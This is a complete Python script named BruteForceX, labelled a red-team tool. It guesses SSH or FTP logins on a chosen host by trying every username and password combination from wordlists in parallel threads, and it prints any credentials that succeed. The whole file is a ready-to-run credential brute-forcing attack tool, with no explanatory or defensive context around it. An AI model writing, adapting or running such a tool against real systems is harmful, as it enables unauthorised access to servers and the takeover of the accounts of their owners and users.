#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
════════════════════════════════════════════════════════════════
 BruteForceX - Blue-Trace Red Team
════════════════════════════════════════════════════════════════
 © 2026 Blue-Trace / Asadullah Sayeedi
 github.com/Asadullah-SaYeedi  |  DO NOT REMOVE THIS HEADER
════════════════════════════════════════════════════════════════
"""
import os, sys, socket, argparse, threading
from concurrent.futures import ThreadPoolExecutor, as_completed
try: import paramiko
except: paramiko=None
import ftplib

class BF:
    def __init__(self, host, port, proto, threads=4):
        self.h=host; self.p=port; self.proto=proto; self.t=threads
        self.att=0; self.found=[]; self.lock=threading.Lock()
    def try_(self, u, pw):
        try:
            if self.proto=='ssh':
                if not paramiko: return False
                c=paramiko.SSHClient(); c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
                c.connect(self.h,self.p,u,pw,timeout=5); c.close(); return True
            elif self.proto=='ftp':
                f=ftplib.FTP(); f.connect(self.h,self.p,timeout=5); f.login(u,pw); f.quit(); return True
        except: return False
        return False
    def worker(self, u, pw):
        ok=self.try_(u,pw)
        with self.lock:
            self.att+=1
            if ok:
                self.found.append((u,pw)); print(f"\n[+] FOUND: {u}:{pw}")
    def run(self, users, pws):
        combos=[(u,p) for u in users for p in pws]
        print(f"[*] {len(combos)} combos, {self.t} threads")
        with ThreadPoolExecutor(max_workers=self.t) as ex:
            fs=[ex.submit(self.worker,u,p) for u,p in combos]
            for i,f in enumerate(as_completed(fs)):
                print(f"\r[*] {i+1}/{len(combos)}",end='',flush=True)
        print(f"\n[+] Done. Found: {len(self.found)}")
        for u,p in self.found: print(f"  {u}:{p}")

if __name__=='__main__':
    p=argparse.ArgumentParser()
    p.add_argument('-t','--target',required=True); p.add_argument('-p','--protocol',default='ssh',choices=['ssh','ftp'])
    p.add_argument('--port',type=int); p.add_argument('-U','--user'); p.add_argument('-u','--users')
    p.add_argument('-P','--passwords',required=True); p.add_argument('-T','--threads',type=int,default=4)
    a=p.parse_args()
    port=a.port or (22 if a.protocol=='ssh' else 21)
    users=[a.user] if a.user else [l.strip() for l in open(a.users) if l.strip()]
    pws=[l.strip() for l in open(a.passwords) if l.strip()]
    BF(a.target,port,a.protocol,a.threads).run(users,pws)